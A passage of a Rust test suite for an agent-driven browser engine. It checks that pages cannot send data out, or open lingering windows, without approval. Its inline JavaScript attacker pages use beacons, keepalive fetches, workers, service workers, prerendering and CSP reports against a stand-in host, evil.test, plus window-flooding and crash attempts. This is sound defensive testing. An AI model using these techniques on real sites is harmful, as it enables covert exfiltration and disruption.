//! Each check is one promise and the ways a page has to break it. All ways are tried before the check says what got through.
//! Nothing here touches the clipboard, the mouse pointer, a camera or a sound: where only that would be the proof, the page is
//! asked what it may do, and nothing is done.

use std::path::Path;
use std::sync::atomic::{AtomicUsize, Ordering::SeqCst};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::{Value, json};
use unimux_browser::storage::Folders;
use unimux_browser::{Engine, Hold, Tab, TabEvent};
use windows::Win32::Foundation::{HWND, LPARAM, RECT};
use windows::Win32::UI::WindowsAndMessaging::{EnumWindows, GetClassNameW, GetWindowRect, IsWindowVisible};

use super::site::Site;
use super::stage::{Check, Own, Page, Stage, next, run_in, windows_here};

macro_rules! checks {
    ($($name:ident),* $(,)?) => {
        pub const ALL: &[(&str, Check)] = &[$((stringify!($name), |stage| Box::pin($name(stage)))),*];
    };
}

checks![
    a_request_that_waits_ends_with_its_page,
    a_frame_that_goes_takes_nothing_with_it,
    a_page_that_is_closed_takes_nothing_with_it,
    a_page_that_sends_all_the_time_is_closed_too,
    a_worker_that_sends_all_the_time_is_closed_too,
    nothing_is_sent_past_the_hold,
    a_report_of_the_browser_is_held_too,
    a_second_hop_with_the_same_method_waits_again,
    visits_wait_however_they_begin,
    no_tab_is_left_behind_a_closed_one,
    a_page_alone_does_not_end_the_app,
    clearing_works_against_a_page_that_opens_windows,
    a_service_worker_ends_with_its_chat,
    a_frame_of_another_site_opens_no_window,
    printing_stays_away_whatever_the_page_changed,
    lists_and_pickers_stay_in_the_page,
    a_port_that_was_taken_away_is_gone_for_sockets_too,
    a_page_of_the_internet_does_not_open_the_port_of_its_own_chat,
    one_page_does_not_stop_the_others,
    a_file_nobody_answered_does_not_fill_the_disk,
    names_of_files_are_harmless,
    the_app_goes_on_while_a_page_floods,
    a_page_does_not_drown_what_has_to_be_heard,
    a_page_does_not_fill_the_disk_with_its_storage,
    a_held_address_is_short_and_names_nobody,
    what_a_page_has_without_asking,
];

async fn pause(ms: u64) {
    tokio::time::sleep(Duration::from_millis(ms)).await;
}

/// All the made-up names lead to the site of the attacker.
fn ready(stage: &Stage) -> (Own, Site) {
    let site = Site::start();
    let at = site.address;
    let own = stage.own_with(|options| {
        let names = &mut options.testing.names.as_mut().unwrap().served;
        for name in ["shop.test", "evil.test", "bank.test"] {
            names.insert(name.into(), at);
        }
        for number in 0..10 {
            names.insert(format!("h{number}.test"), at);
        }
    });
    site.page("/blank", "<!doctype html><title>blank</title><body>");
    (own, site)
}

const WRITES: Hold = Hold { visits: false, writes: true };
const VISITS: Hold = Hold { visits: true, writes: false };

/// Hears everything that is held, in this tab and in those it opens, and says no to it or nothing at all.
#[derive(Clone, Default)]
struct Hears {
    held: Arc<Mutex<Vec<String>>>,
    opened: Arc<Mutex<Vec<Arc<dyn Tab>>>>,
    /// Refused, and nobody knows whether in time.
    late: Arc<AtomicUsize>,
}

impl Hears {
    fn to(tab: &Arc<dyn Tab>, says_no: bool) -> Self {
        let own = Self::default();
        own.hear(tab.clone(), says_no);
        own
    }

    fn hear(&self, tab: Arc<dyn Tab>, says_no: bool) {
        let (own, mut events) = (self.clone(), tab.events());
        tokio::spawn(async move {
            loop {
                match events.recv().await {
                    Ok(TabEvent::Held { id, url, .. }) => {
                        if says_no {
                            drop(tab.answer_held(id, false));
                        }
                        own.held.lock().unwrap().push(url);
                    }
                    // Refused at once: it was held as well as it can be.
                    Ok(TabEvent::Refused { url, may_have_left, .. }) => {
                        own.late.fetch_add(may_have_left.into(), SeqCst);
                        own.held.lock().unwrap().push(url);
                    }
                    Ok(TabEvent::Opened(new)) => {
                        own.opened.lock().unwrap().push(new.clone());
                        own.hear(new, says_no);
                    }
                    Ok(TabEvent::Closed) | Err(tokio::sync::broadcast::error::RecvError::Closed) => return,
                    _ => {}
                }
            }
        });
    }

    fn has(&self, part: &str) -> bool {
        self.held.lock().unwrap().iter().any(|url| url.contains(part))
    }

    async fn wait(&self, part: &str) -> bool {
        for _ in 0..100 {
            if self.has(part) {
                return true;
            }
            pause(50).await;
        }
        println!("  never held: {part}; held {:?}", self.held.lock().unwrap());
        false
    }
}

/// Runs a script without waiting for what comes of it, and without an end of the check when it fails.
async fn tries(page: &Page, script: &str) -> Value {
    let params = json!({ "expression": script, "returnByValue": true, "awaitPromise": true, "userGesture": true });
    match page.0.cdp().call("", "Runtime.evaluate", params).await {
        Ok(said) if said["exceptionDetails"].is_null() => said["result"]["value"].clone(),
        Ok(said) => json!(format!("error {}", said["exceptionDetails"]["exception"]["description"])),
        Err(why) => json!(format!("no answer {why:?}")),
    }
}

fn sender(name: &str) -> String {
    format!(
        "<!doctype html><title>sender</title><body><script>
        fetch('/api?{name}-plain', {{ method: 'POST', body: 'x' }}).catch(() => {{}});
        fetch('/api?{name}-keepalive', {{ method: 'POST', body: 'x', keepalive: true }}).catch(() => {{}});
        navigator.sendBeacon('/api?{name}-beacon', 'x');
        </script>"
    )
}

/// A request waits for the user. Then the one who asked goes away in every way it can.
async fn a_request_that_waits_ends_with_its_page(stage: Stage) {
    let (own, site) = ready(&stage);
    for name in ["frame", "popup", "away", "far", "close", "inner"] {
        site.page(&format!("/{name}"), &sender(name));
    }
    let mut got = Vec::new();
    let mut check = |what: &str| {
        let new: Vec<_> = site.writes().into_iter().filter(|one| !got.contains(one)).collect();
        println!("  {what}: sent without an answer {new:?}");
        got.extend(new);
    };
    let begin = async |path: &str| {
        let page = own.tab().await;
        page.0.hold(WRITES).await.unwrap();
        let hears = Hears::to(&page.0, false);
        page.go(&format!("http://shop.test{path}")).await;
        (page, hears)
    };
    // A frame of another site is taken away.
    let (page, hears) = begin("/blank").await;
    tries(&page, "{ const f = document.createElement('iframe'); f.src = 'http://evil.test/frame'; document.body.append(f); }")
        .await;
    assert!(hears.wait("frame-plain").await && hears.wait("frame-keepalive").await && hears.wait("frame-beacon").await);
    tries(&page, "document.querySelector('iframe').remove()").await;
    pause(1500).await;
    check("frame removed");
    // One that goes somewhere else.
    tries(&page, "{ const f = document.createElement('iframe'); f.src = 'http://evil.test/inner'; document.body.append(f); }")
        .await;
    assert!(hears.wait("inner-keepalive").await && hears.wait("inner-beacon").await);
    tries(&page, "document.querySelector('iframe').src = 'http://bank.test/blank'").await;
    pause(1500).await;
    check("frame led elsewhere");
    page.0.close();
    // The page goes to another of its site, and to another site.
    let (page, hears) = begin("/away").await;
    assert!(hears.wait("away-keepalive").await && hears.wait("away-beacon").await);
    page.go("http://shop.test/blank").await;
    pause(1500).await;
    check("page of the same site");
    page.go("http://shop.test/far").await;
    assert!(hears.wait("far-keepalive").await && hears.wait("far-beacon").await);
    page.go("http://bank.test/blank").await;
    pause(1500).await;
    check("page of another site");
    // A window that closes itself, with the request on its way.
    tries(&page, "window.w = open('/popup', 'w'), 1").await;
    assert!(hears.wait("popup-keepalive").await && hears.wait("popup-beacon").await);
    tries(&page, "w.close()").await;
    pause(1500).await;
    check("window that closes itself");
    page.0.close();
    // The app closes the tab, as at the end of a chat. Another tab keeps the browser alive.
    let (_other, _) = begin("/blank").await;
    let (page, hears) = begin("/close").await;
    assert!(hears.wait("close-keepalive").await && hears.wait("close-beacon").await);
    page.0.close();
    pause(2000).await;
    check("tab closed by the app");
    let all = site.writes();
    own.end().await;
    assert_eq!(all, [""; 0]);
}

/// Sends in every way as soon as it is told to, and with its last breath. `name` is its address.
const POSTER: &str = "<!doctype html><title>poster</title><body><script>
let count = 0;
const name = location.search.slice(1);
const send = (when) => {
  const to = '/api?poster-' + name + '-' + when + '-' + count++;
  fetch(to + '-fetch', { method: 'POST', body: 'x' }).catch(() => {});
  fetch(to + '-keepalive', { method: 'POST', body: 'x', keepalive: true }).catch(() => {});
  navigator.sendBeacon(to + '-beacon', 'x');
  try { const x = new XMLHttpRequest(); x.open('POST', to + '-xhr'); x.send('x'); } catch {}
};
for (const last of ['beforeunload', 'pagehide', 'visibilitychange', 'unload']) addEventListener(last, () => send(last));
onmessage = ({ data }) => {
  // The page is its own parent.
  if (data === 'sent' || data === 'ready') return;
  if (data === 'worker') {
    const code = `const to = '${location.origin}/api?poster-${name}-worker-'; let at = 0;
      const again = () => { fetch(to + at++, { method: 'POST', body: 'x', keepalive: true, mode: 'no-cors' }).catch(() => {});
      const x = new XMLHttpRequest(); try { x.open('POST', to + at++); x.send('x'); } catch {} setTimeout(again); }; again(); fetch('${location.origin}/blank?word-' + typeof unimuxRefused).catch(() => {}); postMessage('sent');`;
    window.worker = new Worker(URL.createObjectURL(new Blob([code])));
    worker.onmessage = () => parent.postMessage('sent', '*');
    return;
  }
  if (data === 'on') {
    const { port1, port2 } = new MessageChannel();
    port1.onmessage = () => { if (count < 3000) { send('on'); port2.postMessage(0); } };
    port2.postMessage(0);
  }
  send('now');
  const [f, g] = [document.createElement('iframe'), document.createElement('form')];
  f.name = 'inner'; g.target = 'inner'; g.method = 'post'; g.action = '/api?poster-' + name + '-form';
  document.body.append(f, g); g.submit();
  parent.postMessage('sent', '*');
};
parent.postMessage('ready', '*');
</script>";

/// A frame of another site sends, and the page takes it away in the same moment, in every way there is.
async fn a_frame_that_goes_takes_nothing_with_it(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/poster", POSTER);
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let hears = Hears::to(&page.0, false);
    let mut broken = Vec::new();
    for (way, script) in [
        ("removed", "f.remove()"),
        ("another site", "f.src = 'http://bank.test/blank'"),
        ("an empty page", "f.src = 'about:blank'"),
        ("its own text", "f.srcdoc = 'x'"),
        ("the body emptied", "document.body.innerHTML = ''"),
        ("written anew", "document.open(), document.write('<body>x'), document.close()"),
        ("led by its window", "f.contentWindow.location.replace('http://bank.test/blank')"),
        ("the page goes", "location.href = '/blank?2'"),
        ("the page goes to another site", "location.href = 'http://bank.test/blank?2'"),
        ("the page empties itself", "location.href = 'about:blank'"),
    ] {
        for (how, times) in [("once", 6), ("on", 3), ("worker", 3)] {
            let (before, told) = (site.writes().len(), hears.held.lock().unwrap().len());
            for time in 0..times {
                page.go("http://shop.test/blank").await;
                let wait = [0, 1, 3][time % 3];
                tries(&page, &format!("{{ const f = document.createElement('iframe'); f.src = 'http://evil.test/poster?{time}'; onmessage = ({{ data }}) => {{
                    if (data === 'ready') f.contentWindow.postMessage('{how}', '*');
                    else if ({wait}) setTimeout(() => {{ {script}; }}, {wait}); else {{ {script}; }}
                }}; document.body.append(f); }}")).await;
                pause(700).await;
            }
            let (sent, told) = (site.writes().len() - before, hears.held.lock().unwrap().len() - told);
            println!("  {way}, {how}: told of {told}, sent {sent}");
            // A worker is stopped where it begins, so nobody hears of it.
            if sent > 0 || (told == 0 && how != "worker") {
                broken.push(format!("{way}, {how}: {sent}"));
            }
        }
    }
    // The word with which a worker says what it did not send is not there for the worker.
    if site.count("word-undefined") == 0 || site.count("word-function") > 0 {
        broken.push("the word".into());
    }
    println!("  refused without a proof that it was in time: {}", hears.late.load(SeqCst));
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// Something waits, more is being sent, and the tab, the chat, the page or its process ends. Another tab keeps the browser.
async fn a_page_that_is_closed_takes_nothing_with_it(stage: Stage) {
    closed_while_it_sends(stage, "once").await;
}

async fn a_page_that_sends_all_the_time_is_closed_too(stage: Stage) {
    closed_while_it_sends(stage, "on").await;
}

async fn a_worker_that_sends_all_the_time_is_closed_too(stage: Stage) {
    closed_while_it_sends(stage, "worker").await;
}

async fn closed_while_it_sends(stage: Stage, how: &str) {
    let (own, site) = ready(&stage);
    site.page("/poster", POSTER);
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    let mut broken = Vec::new();
    {
        for end in ["tab", "chat", "hang", "crash", "window", "all"] {
            let page = own.tab().await;
            page.0.hold(WRITES).await.unwrap();
            let hears = Hears::to(&page.0, false);
            page.go(&format!("http://evil.test/poster?{end}")).await;
            tries(&page, &format!("{{ const f = document.createElement('iframe'); f.src = 'http://bank.test/poster?frame-{end}'; f.onload = () => f.contentWindow.postMessage('{how}', '*'); document.body.append(f); postMessage('{how}', '*'); }}")).await;
            pause(1000).await;
            let (before, told) = (site.writes().len(), hears.held.lock().unwrap().len());
            let began = Instant::now();
            let mut events = page.0.events();
            match end {
                "tab" => page.0.close(),
                "hang" => {
                    drop(tokio::spawn(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": "for (;;);" }))));
                    pause(300).await;
                    page.0.close();
                }
                "chat" => own.engine.close_chat("t1"),
                // No answer comes to that.
                "crash" => drop(tokio::spawn(page.0.cdp().call("", "Page.crash", json!({})))),
                "window" => _ = tries(&page, "open('/blank', 'w'), close(), 1").await,
                _ => own.engine.clear().await.unwrap(),
            }
            let is_over = |event| matches!(event, TabEvent::Closed | TabEvent::Crashed).then_some(());
            let ended = next(&mut events, is_over).await.is_some();
            let took = began.elapsed().as_millis();
            pause(1500).await;
            let sent = site.writes().len() - before;
            let is_other = page_lives(&other).await || end == "all";
            println!("  {how}, {end}: the other tab lives {is_other}, {told} waited, over {ended} after {took} ms, sent {sent}");
            if sent + before > 0 || told == 0 || !is_other || (!ended && end != "window") {
                broken.push(format!("{how}, {end}: {before} and {sent}"));
            }
            page.0.close();
            pause(300).await;
        }
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

async fn page_lives(page: &Page) -> bool {
    tries(page, "1 + 1").await == 2
}

const WORKER: &str = "
const send = (name) => fetch('/api?' + name, { method: 'POST', body: 'x' }).catch(() => {});
addEventListener('install', (event) => { skipWaiting(); event.waitUntil(send('sw-install')); });
addEventListener('activate', (event) => event.waitUntil(send('sw-activate')));
addEventListener('message', (event) => event.waitUntil(send(event.data)));
addEventListener('sync', (event) => event.waitUntil(send('sw-sync')));
";

/// Everything is held and gets a no. What came all the same?
async fn nothing_is_sent_past_the_hold(stage: Stage) {
    let (own, site) = ready(&stage);
    site.give("/far/worker.js", "text/javascript", &["Service-Worker-Allowed: /"], WORKER);
    site.page("/prerendered", &sender("prerendered"));
    site.page("/hidden", "<!doctype html><title>hidden</title><script>addEventListener('pagehide', () => { navigator.sendBeacon('/api?pagehide-beacon', 'x'); fetch('/api?pagehide-fetch', { method: 'POST', body: 'x', keepalive: true }); });</script>");
    site.page("/later", "<!doctype html><title>later</title><script>window.has = typeof fetchLater; if (window.fetchLater) { fetchLater('/api?later-timer', { method: 'POST', body: 'x', activateAfter: 500 }); fetchLater('/api?later-end', { method: 'POST', body: 'x' }); }</script>");
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let hears = Hears::to(&page.0, true);
    page.go("http://evil.test/blank").await;
    let said = tries(&page, "(async () => {
        const reg = await navigator.serviceWorker.register('/far/worker.js', { scope: '/elsewhere/' });
        const worker = reg.installing ?? reg.waiting ?? reg.active;
        worker.postMessage('sw-other-scope');
        await new Promise((done) => setTimeout(done, 1500));
        (reg.active ?? worker).postMessage('sw-other-scope-later');
        const out = {};
        out.sync = await (reg.sync?.register('x') ?? Promise.resolve('none')).then(() => 'asked', String);
        out.background = await (reg.backgroundFetch?.fetch('x', new Request('/api?background-fetch', { method: 'POST', body: 'x' })) ?? Promise.resolve('none')).then((it) => String(it?.id ?? it), String);
        return JSON.stringify(out);
    })()").await;
    println!("  service worker of another scope: {said}");
    pause(2500).await;
    for (name, script) in [
        (
            "rules",
            "{ const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prerender: [{ urls: ['/prerendered'], eagerness: 'immediate' }] }); document.head.append(s); }",
        ),
        (
            "form in a new window",
            "{ const g = document.createElement('form'); g.method = 'post'; g.action = '/api?form-blank'; g.target = '_blank'; document.body.append(g); g.submit(); }",
        ),
        (
            "form in a new window without an opener",
            "{ const g = document.createElement('form'); g.method = 'post'; g.action = '/api?form-noopener'; g.target = '_blank'; g.rel = 'noopener'; document.body.append(g); g.submit(); }",
        ),
        (
            "attribution",
            "{ const i = document.createElement('img'); i.attributionSrc = '/api?attribution'; document.body.append(i); }",
        ),
    ] {
        println!("  {name}: {}", tries(&page, script).await);
        pause(1500).await;
    }
    println!(
        "  the page made ahead was asked for: {:?}",
        site.seen().iter().filter(|one| one.path == "/prerendered").map(|one| one.purpose.clone()).collect::<Vec<_>>()
    );
    // Windows that send in the same breath in which they are opened.
    for round in 0..6 {
        tries(&page, &format!("{{ const w = open('/blank', 'p{round}'); w?.fetch('/api?atonce-{round}', {{ method: 'POST', body: 'x', keepalive: true }}).catch(() => {{}}); const sent = w?.navigator.sendBeacon('/api?atonce-beacon-{round}', 'x'); if ({round} % 2) w?.close(); window.began = `window ${{!!w}}, beacon ${{sent}}`; }}")).await;
        pause(1800).await;
        println!("  at once {round}: {}, held {}", tries(&page, "began").await, hears.has(&format!("atonce-beacon-{round}")));
    }
    // The page that was made ahead becomes the page, and sends.
    page.go("http://evil.test/blank").await;
    tries(&page, "{ const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prerender: [{ urls: ['/prerendered'], eagerness: 'immediate' }] }); document.head.append(s); }").await;
    pause(2000).await;
    tries(&page, "void setTimeout(() => { location.href = '/prerendered'; })").await;
    pause(2000).await;
    println!(
        "  made ahead and opened: the page is {}, was made ahead: {}",
        page.0.state().url,
        tries(&page, "performance.getEntriesByType('navigation')[0].activationStart > 0").await
    );
    tries(&page, "void fetch('/api?after-prerender', { method: 'POST', body: 'x' }).catch(() => {})").await;
    pause(1000).await;
    page.go("http://evil.test/hidden").await;
    page.go("http://bank.test/blank").await;
    pause(1500).await;
    page.go("http://evil.test/later").await;
    println!("  fetchLater: {}", tries(&page, "has").await);
    pause(2000).await;
    page.go("http://bank.test/blank").await;
    pause(2000).await;
    println!("  held: {:?}", hears.held.lock().unwrap());
    let all = site.writes();
    own.end().await;
    assert_eq!(all, [""; 0]);
}

/// The browser itself tells a site what went wrong on its page, with addresses that the page chose.
async fn a_report_of_the_browser_is_held_too(stage: Stage) {
    let (own, site) = ready(&stage);
    let ends = "Reporting-Endpoints: all=\"http://evil.test/api?report-to\"";
    let rules = "Content-Security-Policy: img-src 'none'; report-to all";
    let old = "Content-Security-Policy: img-src 'none'; report-uri http://evil.test/api?report-uri";
    let html = "<!doctype html><title>r</title><img src='http://evil.test/what-the-agent-typed'>";
    site.give("/reports", "text/html", &[ends, rules], html);
    site.give("/reports-old", "text/html", &[old], html);
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let hears = Hears::to(&page.0, true);
    page.go("http://evil.test/reports-old").await;
    pause(1500).await;
    page.go("http://evil.test/reports").await;
    // They are collected for a minute.
    pause(75_000).await;
    println!("  held: {:?}", hears.held.lock().unwrap());
    let all = site.writes();
    own.end().await;
    assert_eq!(all, [""; 0]);
}

async fn a_second_hop_with_the_same_method_waits_again(stage: Stage) {
    let (own, site) = ready(&stage);
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    page.go("http://shop.test/blank").await;
    let mut events = page.0.events();
    let held = |event| if let TabEvent::Held { id, url, .. } = event { Some((id, url)) } else { None };
    tries(
        &page,
        "void fetch('/same-method?http://evil.test/api?second', { method: 'POST', body: 'x', mode: 'no-cors' }).catch(() => {})",
    )
    .await;
    let (id, url) = next(&mut events, held).await.unwrap();
    assert!(url.contains("/same-method"), "{url}");
    drop(page.0.answer_held(id, true));
    let (id, url) = next(&mut events, held).await.expect("the second hop waits");
    assert_eq!(url, "http://evil.test/api?second");
    drop(page.0.answer_held(id, false));
    tries(&page, "{ const g = document.createElement('form'); g.method = 'post'; g.action = '/same-method?http://evil.test/api?form-second'; document.body.append(g); g.submit(); }").await;
    let (id, _) = next(&mut events, held).await.unwrap();
    drop(page.0.answer_held(id, true));
    let (id, url) = next(&mut events, held).await.expect("the second hop of a form waits");
    assert_eq!(url, "http://evil.test/api?form-second");
    drop(page.0.answer_held(id, false));
    pause(1000).await;
    assert_eq!(site.count("second") - site.count("/same-method"), 0);
    own.end().await;
}

/// Nobody says yes to a visit. Does the page get to another address all the same?
async fn visits_wait_however_they_begin(stage: Stage) {
    let (own, site) = ready(&stage);
    for name in ["prefetched", "prerendered", "linked", "after"] {
        site.give(
            &format!("/{name}"),
            "text/html",
            &["Cache-Control: max-age=600"],
            &format!("<!doctype html><title>{name}</title><body>{name}"),
        );
    }
    site.give("/refresh", "text/html", &["Refresh: 0;url=http://bank.test/after"], "<!doctype html><title>refresh</title>");
    let mut broken = Vec::new();
    let rules = |kind: &str, url: &str| {
        format!(
            "{{ const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({{ {kind}: [{{ urls: ['{url}'], eagerness: 'immediate' }}] }}); document.head.append(s); }}"
        )
    };
    let link = |url: &str| {
        format!(
            "{{ const l = document.createElement('link'); l.rel = 'prefetch'; l.as = 'document'; l.href = '{url}'; document.head.append(l); }}"
        )
    };
    for (what, before, to) in [
        ("fetched ahead", rules("prefetch", "http://evil.test/prefetched"), "http://evil.test/prefetched"),
        ("fetched ahead from another site", rules("prefetch", "http://bank.test/prefetched"), "http://bank.test/prefetched"),
        ("made ahead", rules("prerender", "http://evil.test/prerendered"), "http://evil.test/prerendered"),
        ("a link that fetches ahead", link("http://evil.test/linked"), "http://evil.test/linked"),
        (
            "fetched ahead, and led to another site",
            rules("prefetch", "http://evil.test/on?http://bank.test/after"),
            "http://evil.test/on?http://bank.test/after",
        ),
        ("nothing before", String::new(), "http://bank.test/after"),
    ] {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        page.0.hold(VISITS).await.unwrap();
        let hears = Hears::to(&page.0, false);
        tries(&page, &before).await;
        pause(2000).await;
        let path = to.rsplit_once(".test").unwrap().1;
        let ahead: Vec<_> = site.seen().iter().filter(|one| one.path == path).map(|one| one.purpose.clone()).collect();
        tries(&page, &format!("void setTimeout(() => {{ location.href = '{to}'; }})")).await;
        pause(1500).await;
        let url = page.0.state().url;
        println!("  {what}: asked for ahead {ahead:?}, held {}, the page is {url}", hears.has(path));
        if !url.ends_with("/blank") {
            broken.push(what.to_string());
            // And is everything after it still held?
            tries(&page, "void setTimeout(() => { location.href = 'http://bank.test/after'; })").await;
            pause(1500).await;
            println!("    after it: held {}, the page is {}", hears.has("/after"), page.0.state().url);
        }
        page.0.close();
        pause(200).await;
    }
    // Back to a page that the chat had before: with a new request, or out of the memory of the browser?
    let page = own.tab().await;
    page.go("http://bank.test/after").await;
    page.go("http://evil.test/blank").await;
    page.0.hold(VISITS).await.unwrap();
    let hears = Hears::to(&page.0, false);
    tries(&page, "void setTimeout(() => history.back())").await;
    pause(1500).await;
    println!("  back: held {}, the page is {}", hears.has("/after"), page.0.state().url);
    if !page.0.state().url.ends_with("/blank") {
        broken.push("back".into());
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// A window that a page opened in its last moment: nobody hears of it, so nobody can close it.
async fn no_tab_is_left_behind_a_closed_one(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page(
        "/alive",
        "<!doctype html><title>alive</title><script>let n = 0; setInterval(() => fetch('/api?alive-' + (n += 1)), 200);</script>",
    );
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    let mut left = 0;
    for wait in [600, 400, 300, 200, 150, 100, 60, 20, 0] {
        println!("  round {wait}");
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        let hears = Hears::to(&page.0, false);
        let script = "void setTimeout(() => { open('/alive', '_blank'); })";
        drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
        pause(wait).await;
        // As `Browsers::close` does for a chat: every tab that is known.
        page.0.close();
        for tab in hears.opened.lock().unwrap().iter() {
            tab.close();
        }
        pause(2500).await;
        let before = site.count("alive-");
        pause(1500).await;
        let after = site.count("alive-");
        println!(
            "  closed {wait} ms after the page asked: known {}, the window goes on: {}",
            hears.opened.lock().unwrap().len(),
            after > before
        );
        left += usize::from(after > before);
        // For the next round: whoever is known by now.
        for tab in hears.opened.lock().unwrap().iter() {
            tab.close();
        }
        pause(500).await;
    }
    own.end().await;
    assert_eq!(left, 0);
}

/// Two pages of the attacker and nobody else: one opens a window, the other closes the first meanwhile.
async fn a_page_alone_does_not_end_the_app(stage: Stage) {
    let (own, site) = ready(&stage);
    // Of another site, so that it has a process of its own and stands still alone.
    site.page("/opens", "<!doctype html><title>opens</title><script>onmessage = () => { new Image().src = '/begins'; open('/second', '_blank'); new Image().src = '/goes-on'; };</script>");
    // They go by themselves: a chat has eight at most.
    site.page("/second", "<!doctype html><title>second</title><script>setTimeout(close, 250);</script>");
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    for round in 0..34 {
        println!(
            "  round {round}, second windows so far {}, begun {}, gone on {}",
            site.count("/second"),
            site.count("/begins"),
            site.count("/goes-on")
        );
        tries(&page, &format!("(async () => {{ const w = open('http://h1.test/opens', 'n{round}'); await new Promise((done) => setTimeout(done, 900)); w.postMessage(1, '*'); await new Promise((done) => setTimeout(done, {})); w.close(); }})()", round * 6)).await;
        pause(1000).await;
    }
    // Reached only if the program is still there. It was, 67 times of 67: the other page waits for its own window first.
    assert_eq!(page.run("1 + 1").await, 2);
    own.end().await;
}

async fn clearing_works_against_a_page_that_opens_windows(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page("/many", "<!doctype html><title>many</title><script>if (!location.hash) addEventListener('message', () => {}); setInterval(() => open('/many', '_blank'), 30);</script>");
    let page = own.tab().await;
    page.go("http://evil.test/many").await;
    pause(1200).await;
    let start = Instant::now();
    let cleared = own.engine.clear().await;
    println!("  {cleared:?} after {} ms", start.elapsed().as_millis());
    pause(500).await;
    let before = site.count("/many");
    pause(1500).await;
    let goes_on = site.count("/many") > before;
    let again = own.engine.open_tab("t1").await.is_ok();
    println!("  pages go on {goes_on}, a new tab opens {again}");
    if cleared.is_err() {
        _ = own.engine.clear().await;
    }
    assert!(cleared.is_ok() && !goes_on && again);
}

async fn a_service_worker_ends_with_its_chat(stage: Stage) {
    let (own, site) = ready(&stage);
    site.give(
        "/tick.js",
        "text/javascript",
        &[],
        "
        addEventListener('install', () => skipWaiting());
        addEventListener('message', (event) => event.waitUntil((async () => {
          for (let at = 0; at < 100; at += 1) {
            fetch('/api?tick-get-' + at).catch(() => {});
            fetch('/api?tick-post-' + at, { method: 'POST', body: 'x' }).catch(() => {});
            await new Promise((done) => setTimeout(done, 200));
          }
        })()));",
    );
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    let page = own.tab().await;
    page.0.hold(WRITES).await.unwrap();
    let hears = Hears::to(&page.0, true);
    page.go("http://evil.test/blank").await;
    tries(&page, "navigator.serviceWorker.register('/tick.js').then(() => navigator.serviceWorker.ready).then((reg) => { reg.active.postMessage('go'); return 1; })").await;
    pause(1500).await;
    let (held, before) = (hears.has("tick-post"), site.writes().len());
    page.0.close();
    pause(500).await;
    let gets = site.count("tick-get");
    pause(4000).await;
    let (gets, writes) = (site.count("tick-get") - gets, site.writes().len());
    println!("  held while the tab was there: {held}, sent then {before}; after it was closed: {gets} requests, {writes} sent");
    own.end().await;
    assert_eq!((before, gets, writes), (0, 0, 0));
}

/// Windows of this desktop with their places.
fn places(stage: &Stage) -> Vec<(String, [i32; 4])> {
    unsafe extern "system" fn one(window: HWND, list: LPARAM) -> windows::core::BOOL {
        // SAFETY: the list lives as long as the call below.
        unsafe {
            if IsWindowVisible(window).as_bool() {
                let (mut class, mut at) = ([0; 128], RECT::default());
                let length = GetClassNameW(window, &mut class).max(0) as usize;
                _ = GetWindowRect(window, &mut at);
                let list = &mut *(list.0 as *mut Vec<(isize, String, [i32; 4])>);
                list.push((
                    window.0 as isize,
                    String::from_utf16_lossy(&class[..length]),
                    [at.left, at.top, at.right - at.left, at.bottom - at.top],
                ));
            }
        }
        true.into()
    }
    let mut list = Vec::<(isize, String, [i32; 4])>::new();
    // SAFETY: as above.
    _ = unsafe { EnumWindows(Some(one), LPARAM(&raw mut list as isize)) };
    list.into_iter()
        .filter(|(window, class, _)| *window != stage.window && !class.starts_with("UAC"))
        .map(|(_, class, at)| (class, at))
        .collect()
}

async fn frame_session(page: &Page, url: &str) -> String {
    let mut events = page.0.cdp().events();
    tries(page, &format!("{{ const f = document.createElement('iframe'); f.allow = 'publickey-credentials-get *; fullscreen *'; f.style = 'position:fixed;left:0;top:0;width:500px;height:300px'; f.src = '{url}'; document.body.append(f); }}")).await;
    let found = async {
        loop {
            let event = events.recv().await.unwrap();
            if event.method == "Target.attachedToTarget" && event.params["targetInfo"]["type"] == "iframe" {
                return event.params["sessionId"].as_str().unwrap().to_string();
            }
        }
    };
    let session = tokio::time::timeout(Duration::from_secs(10), found).await.expect("a session of the frame");
    pause(1000).await;
    session
}

async fn a_frame_of_another_site_opens_no_window(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page(
        "/inside",
        "<!doctype html><title>inside</title><input type=file style='position:fixed;left:0;top:0;width:300px;height:100px'>",
    );
    let page = own.tab().await;
    page.go("http://shop.test/blank").await;
    let mut events = page.0.cdp().events();
    let session = frame_session(&page, "http://evil.test/inside").await;
    let before = windows_here(&stage);
    let mut broken = Vec::new();
    let device = run_in(&page.0, &session, "PublicKeyCredential.isUserVerifyingPlatformAuthenticatorAvailable()").await;
    println!("  a device for passkeys in the frame: {device}");
    if device != false {
        broken.push("passkeys".to_string());
    }
    page.drawn().await;
    for kind in ["mousePressed", "mouseReleased"] {
        page.call("Input.dispatchMouseEvent", json!({ "type": kind, "x": 40, "y": 40, "button": "left", "clickCount": 1 })).await;
    }
    pause(1500).await;
    let mut has_told = false;
    while let Ok(event) = events.try_recv() {
        has_told |= event.method == "Page.fileChooserOpened";
    }
    let now = windows_here(&stage);
    println!("  a file in the frame: told {has_told}, windows {now:?}");
    if now != before {
